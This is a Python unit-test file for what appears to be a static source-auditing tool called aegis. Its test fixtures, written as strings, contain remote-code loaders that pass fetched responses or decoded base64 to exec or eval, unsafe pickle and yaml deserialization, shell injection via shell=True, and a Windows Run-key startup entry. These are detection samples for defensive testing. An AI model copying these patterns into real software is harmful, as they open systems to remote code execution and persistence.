import contextlib
import io
import json
import tempfile
import unittest
from pathlib import Path

from aegis.cli import main
from aegis.reporting import render_json
from aegis.source_audit import audit_source_tree


class LocalSourceAudit(unittest.TestCase):
    def audit(self, files: dict[str, str]):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            for name, source in files.items():
                path = root / name
                path.parent.mkdir(parents=True, exist_ok=True)
                path.write_text(source, encoding="utf-8")
            yield audit_source_tree(root)

    def test_remote_response_to_exec_is_reported_as_remote_loader(self):
        source = (
            "import requests\n"
            "def update(url):\n"
            "    response = requests.get(url)\n"
            "    payload = response.text\n"
            "    exec(payload)\n"
        )
        for result in self.audit({"app.py": source}):
            rules = {finding.rule_id for finding in result.findings}
            self.assertIn("AEG-SRC-001", rules)
            self.assertIn("AEG-SRC-002", rules)
            self.assertEqual(result.stats["requests_sent"], 0)
            self.assertFalse(result.config["file_execution"])

    def test_unsafe_deserialization_and_shell_execution(self):
        source = (
            "import pickle, subprocess, yaml\n"
            "def decode(blob):\n"
            "    value = pickle.loads(blob)\n"
            "    config = yaml.load(value)\n"
            "    subprocess.run('tool ' + str(config), shell=True)\n"
        )
        for result in self.audit({"service.py": source}):
            rules = {finding.rule_id for finding in result.findings}
            self.assertIn("AEG-SRC-003", rules)
            self.assertIn("AEG-SRC-004", rules)

    def test_encoded_dynamic_execution_is_flagged(self):
        source = (
            "import base64\n"
            "def start(value):\n"
            "    decoded = base64.b64decode(value)\n"
            "    exec(decoded)\n"
        )
        for result in self.audit({"loader.py": source}):
            rules = {finding.rule_id for finding in result.findings}
            self.assertIn("AEG-SRC-007", rules)

    def test_javascript_remote_dynamic_execution_is_flagged(self):
        source = (
            "async function update(url) {\n"
            "  const response = await fetch(url);\n"
            "  const code = await response.text();\n"
            "  eval(code);\n"
            "}\n"
        )
        for result in self.audit({"web/app.js": source}):
            rules = {finding.rule_id for finding in result.findings}
            self.assertIn("AEG-SRC-001", rules)
            self.assertIn("AEG-SRC-002", rules)

    def test_startup_registry_registration_is_flagged(self):
        source = (
            "import winreg\n"
            "key = winreg.CreateKey(winreg.HKEY_CURRENT_USER, "
            "r'Software\\Microsoft\\Windows\\CurrentVersion\\Run')\n"
            "winreg.SetValueEx(key, 'Aegis', 0, winreg.REG_SZ, 'app.exe')\n"
        )
        for result in self.audit({"startup.py": source}):
            self.assertIn("AEG-SRC-005", {finding.rule_id for finding in result.findings})

    def test_cli_writes_standard_reports_and_applies_fail_gate(self):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory) / "project"
            root.mkdir()
            (root / "loader.py").write_text(
                "import requests\n"
                "response = requests.get('https://updates.example/code')\n"
                "exec(response.text)\n",
                encoding="utf-8",
            )
            out, err = io.StringIO(), io.StringIO()
            with contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
                code = main(["audit", str(root), "--format", "json",
                             "--output-dir", str(Path(directory) / "reports")])
            self.assertEqual(code, 1, err.getvalue())
            self.assertIn("Files:", out.getvalue())
            reports = list((Path(directory) / "reports").rglob("*.json"))
            self.assertEqual(len(reports), 1)
            report = json.loads(reports[0].read_text(encoding="utf-8"))
            self.assertIn("AEG-SRC-002", {item["rule_id"] for item in report["findings"]})

    def test_secrets_are_redacted_from_reports(self):
        fake_secret = "ghp_" + ("A" * 36)
        source = f'TOKEN = "{fake_secret}"\n'
        for result in self.audit({"config.py": source}):
            self.assertIn("AEG-SRC-006", {finding.rule_id for finding in result.findings})
            report = render_json(result)
            self.assertNotIn(fake_secret, report)
            self.assertIn("******", report)

    def test_excluded_directories_are_not_scanned(self):
        for result in self.audit({
            "app.py": "VALUE = 1\n",
            ".venv/lib/python/site-packages/hidden.py": "exec(payload)\n",
            "node_modules/pkg/index.js": "eval(remoteCode);\n",
        }):
            self.assertEqual(result.stats["source_files_examined"], 1)
            self.assertEqual(result.findings, [])

    def test_file_limit_is_enforced_and_reported_as_incomplete(self):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            (root / "a.py").write_text("VALUE = 1\n", encoding="utf-8")
            (root / "b.py").write_text("VALUE = 2\n", encoding="utf-8")
            result = audit_source_tree(root, max_files=1)
        self.assertEqual(result.status.value, "completed_with_gaps")
        self.assertEqual(result.stats["source_files_examined"], 1)
        self.assertEqual(result.stats["source_files_seen"], 1)
        self.assertTrue(result.stats["source_file_limit_reached"])

    def test_parse_errors_and_oversized_files_mark_assessment_incomplete(self):
        with tempfile.TemporaryDirectory() as directory:
            root = Path(directory)
            (root / "broken.py").write_text("def broken(:\n    pass\n", encoding="utf-8")
            (root / "large.js").write_text("x" * 500, encoding="utf-8")
            result = audit_source_tree(root, max_file_bytes=100)
        self.assertEqual(result.status.value, "completed_with_gaps")
        self.assertEqual(result.stats["source_files_skipped_large"], 1)
        self.assertEqual(result.checks[0].status.value, "partial")


if __name__ == "__main__":
    unittest.main()
